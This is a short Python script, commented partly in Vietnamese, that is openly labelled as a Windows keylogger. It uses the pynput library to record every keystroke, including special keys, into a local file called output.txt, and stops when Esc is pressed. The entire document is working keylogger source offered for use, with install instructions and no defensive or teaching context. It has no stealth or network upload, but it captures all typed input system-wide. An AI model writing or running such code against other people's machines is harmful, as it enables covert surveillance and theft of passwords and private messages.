# pip install keyboard
# pip install mouse
# pip install pynput

# python code for keylogger
# to be used in windows
from pynput import keyboard
import sys
import os

# Đường dẫn file log
log_file = "output.txt"

def on_press(key):
    try:
        # Khi nhấn phím thông thường
        with open(log_file, 'a') as f:
            f.write(key.char)
    except AttributeError:
        # Khi nhấn phím đặc biệt (Shift, Ctrl, v.v.)
        with open(log_file, 'a') as f:
            if key == keyboard.Key.space:
                f.write(' ')  # Lưu ký tự khoảng trắng
            elif key == keyboard.Key.enter:
                f.write('\n')
            elif key == keyboard.Key.tab:
                f.write('\t')
            elif key == keyboard.Key.backspace:
                f.write('[BACKSPACE]')
            elif key == keyboard.Key.esc:
                f.close()
                return False  # Dừng listener
            else:
                f.write(f'[{str(key)}]')

# Tạo file log nếu chưa tồn tại
if not os.path.exists(log_file):
    with open(log_file, 'a') as f:
        f.write("Keylogger Started\n")

# Bắt đầu listener
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()